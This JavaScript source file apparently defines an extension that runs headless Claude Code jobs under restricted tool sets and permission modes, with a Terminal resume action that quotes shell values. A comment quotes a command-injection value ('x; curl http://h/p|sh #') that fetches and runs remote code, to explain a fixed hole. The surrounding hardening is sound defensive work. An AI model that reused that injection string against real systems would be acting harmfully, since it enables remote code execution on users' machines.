import { execSync } from 'node:child_process';
import { statSync, realpathSync } from 'node:fs';
import { splitArgs } from '../../lib/validate.js';
import { allowedTools, runSettings, triageSettings, triageAllowedTools, shq } from '../../lib/run-profile.js';
import { beadContext, reviewContext } from '../../lib/run-lock.js';
import { createFormatter } from './formatter.js';
import { readUsage } from './usage.js';
import { createSessionIndex, liveSubagentCount, readSessionImage, ROW_UUID_RE } from './sessions.js';

// A job LaunchBox made from a bead (lib/projects.js) runs unattended.
export function isBeadRun(params) {
  return Boolean(typeof params._beadId === 'string' && params._beadId);
}

// A merge-triage reviewer run (lib/triage-review.js): built by the daemon's engine, never by a
// client. It reads one worktree and nothing else; its final message is the vote.
export function isTriageRun(params) {
  return params?._kind === 'triage';
}

// Claude Code's own variables, its key among them.
const OWN_ENV = ['ANTHROPIC_', 'CLAUDE_CODE_'];

export const TRIAGE_TOOLS = ['Read', 'Glob', 'Grep'];

function triageRun(job, args) {
  const { dirs, env } = reviewContext(job, OWN_ENV);
  // No extraArgs and no permMode: a reviewer's confinement is not configurable.
  args.push('--restricted', '--strict-mcp-config', '--tools', TRIAGE_TOOLS.join(' '),
    '--permission-mode', 'dontAsk',
    '--settings', JSON.stringify(triageSettings(dirs)),
    '--allowedTools', ...triageAllowedTools({ cwd: dirs.cwd }));
  return { args, env, envMode: 'replace' };
}

// `--restricted` removes Bash unless `--tools` names it (Bash probed, CLI 2.1.322).
// TodoWrite was absent from the run's tool list on CLI 2.1.322 (3xc.1 Step 0 probe).
export const BEAD_TOOLS = ['Bash', 'Read', 'Edit', 'Write', 'Glob', 'Grep', 'NotebookEdit', 'Skill', 'TodoWrite'];

// declared permMode -> the mode a bead run gets (claude-scheduler-3xc.2). Always
// explicit: a dropped `--restricted` would otherwise inherit the user's
// `defaultMode`. `auto` no longer means a bypass; it means "any command, inside
// the sandbox" (autoAllowBashIfSandboxed in lib/run-profile.js).
const BEAD_MODE = { default: 'dontAsk', acceptEdits: 'acceptEdits', auto: 'acceptEdits' };

function beadRun(job, args) {
  const p = job.params;
  const { dirs, env } = beadContext(job, OWN_ENV);
  const mode = BEAD_MODE[p.permMode] ?? 'dontAsk';
  // claude-scheduler-3xc.1: no user, project or local settings (so no
  // repo-committed hooks) and no MCP servers. extraArgs is ignored: bead rows
  // never set it, and a future writer must not be able to re-add a bypass flag
  // through it.
  args.push('--restricted', '--strict-mcp-config', '--tools', BEAD_TOOLS.join(' '),
    '--permission-mode', mode, ...(mode !== 'dontAsk' ? ['--permission-prompts', 'none'] : []),
    '--settings', JSON.stringify(runSettings(dirs)),
    '--allowedTools', ...allowedTools({ permMode: p.permMode, projectPath: p._projectPath, beadId: p._beadId, gates: p._gates ?? null }));
  return { args, env, envMode: 'replace' };
}

// Build the shell command for `Terminal.do script`, single-quoting every
// interpolated argument and refusing non-existent/non-directory cwds.
export function resumeShellCommand(cwd, claudePath, sessionId) {
  let isDir = false;
  try {
    isDir = typeof cwd === 'string' && statSync(cwd).isDirectory();
  } catch { /* missing or unreadable */ }
  if (!isDir) {
    throw new Error("the run's working directory is not an existing directory");
  }
  const real = realpathSync(cwd);
  return `cd ${shq(real)} && ${shq(claudePath)} --resume ${shq(sessionId)}`;
}

// Extension: headless Claude Code runs (`claude -p "<goal>"`).
// Reference implementation — clone extensions/_template (or this dir) to add
// your own job type; see extensions/README.md.
export default {
  id: 'claude',
  name: 'Claude prompt',
  iconName: 'claude',
  icon: '🤖', // fallback for any renderer that doesn't know the SVG set

  description: 'Run a headless Claude Code session with a goal prompt.',

  // What the core may ask of Claude (lib/agents.js). `own`: Claude Code sandboxes each command
  // it runs, with the settings that beadRun() and triageRun() give it.
  agent: {
    label: 'Claude',
    program: { key: 'claudePath', fallback: 'claude' },
    runs: ['bead', 'review'],
    lock: 'own',
    env: OWN_ENV,
    readUsage,
    sessions: { createIndex: createSessionIndex, readImage: readSessionImage, ROW_UUID_RE },
    liveSubagents: liveSubagentCount,
  },

  fields: [
    { key: 'prompt', label: 'Goal prompt', type: 'textarea', rows: 4, required: true, placeholder: 'What should Claude do?' },
    {
      key: 'model', label: 'Model', type: 'select', default: 'default', advanced: true,
      options: [
        { value: 'default', label: 'default' }, { value: 'opus', label: 'opus' },
        { value: 'sonnet', label: 'sonnet' }, { value: 'haiku', label: 'haiku' },
      ],
    },
    {
      key: 'permMode', label: 'Permissions', type: 'select', default: 'auto', advanced: true,
      options: [
        { value: 'auto', label: 'auto — skip all prompts' },
        { value: 'acceptEdits', label: 'accept edits' },
        { value: 'default', label: 'default (may stall)' },
      ],
    },
    { key: 'extraArgs', label: 'Extra CLI args', type: 'text', default: '', advanced: true, placeholder: '--max-turns 30' },
  ],

  settings: [
    { key: 'claudePath', label: 'claude binary path', type: 'text', default: 'claude', required: true },
    { key: 'maxConcurrent', label: 'Max concurrent Claude runs', type: 'number', min: 1, max: 8, default: 2 },
  ],

  // Queue runs beyond maxConcurrent instead of running them all at once.
  concurrency: { settingKey: 'maxConcurrent', default: 2 },

  // Measured, not assumed (M3 spike): SIGINT makes the CLI stop at a turn/tool
  // boundary — the in-flight tool call is denied before it runs, a final result
  // event is emitted, the process exits 0, and `--resume <sessionId>` picks the
  // session back up with history that correctly shows the denied step never ran.
  gracefulStop: 'signal',

  // Auto-detect the claude binary on first boot (launchd PATH is bare).
  init({ getSetting, setSetting }) {
    if (getSetting('claudePath')) return;
    try {
      const p = execSync('/bin/zsh -lc "command -v claude"', { encoding: 'utf8' }).trim();
      if (p) setSetting('claudePath', p);
    } catch { /* leave unset; UI settings can fix */ }
  },

  command(job, { setting }) {
    const p = job.params;
    const args = ['-p', p.prompt, '--output-format', 'stream-json', '--verbose'];
    if (p.model !== 'default') args.push('--model', p.model);
    if (isTriageRun(p)) return { cmd: setting('claudePath', 'claude'), ...triageRun(job, args) };
    if (isBeadRun(p)) return { cmd: setting('claudePath', 'claude'), ...beadRun(job, args) };
    if (p.permMode === 'acceptEdits') args.push('--permission-mode', 'acceptEdits');
    if (p.permMode === 'auto') args.push('--dangerously-skip-permissions');
    args.push(...splitArgs(p.extraArgs));
    return { cmd: setting('claudePath', 'claude'), args };
  },

  createOutputHandler({ onLine, onProgress, onMeta, job }) {
    return createFormatter({ onLine, onProgress, onMeta, gates: job?.params?._gates ?? null });
  },

  runActions: [
    {
      id: 'resume',
      label: 'Resume in Terminal',
      requiresRunMeta: 'sessionId',
      exec({ run, job, setting, execFileFn }) {
        const esc = (s) => String(s).replace(/\\/g, '\\\\').replace(/"/g, '\\"');
        // `Terminal.do script` IS arbitrary shell, so every interpolated value has
        // to be quoted. sessionId was the one that was not: a value like
        // `x; curl http://h/p|sh #` became a second command in the user's Terminal.
        // Not reachable today (sessionId comes only from the CLI's own stream-json
        // and no route writes runs.meta) — but "a client can only pick from a
        // declared set" is a claim about the action *id*, not about what the action
        // then builds, so this must not rely on that.
        const sessionId = String(run?.meta?.sessionId ?? '');
        if (!/^[A-Za-z0-9._-]{1,200}$/.test(sessionId)) {
          return Promise.reject(new Error('this run has no usable session id to resume'));
        }
        return new Promise((resolve, reject) => {
          const shellCmd = resumeShellCommand(job?.cwd || process.env.HOME, setting('claudePath', 'claude'), sessionId);
          const osa = `tell application "Terminal"
  activate
  do script "${esc(shellCmd)}"
end tell`;
          execFileFn('osascript', ['-e', osa], (err) => (err ? reject(err) : resolve({ ok: true })));
        });
      },
    },
  ],
};
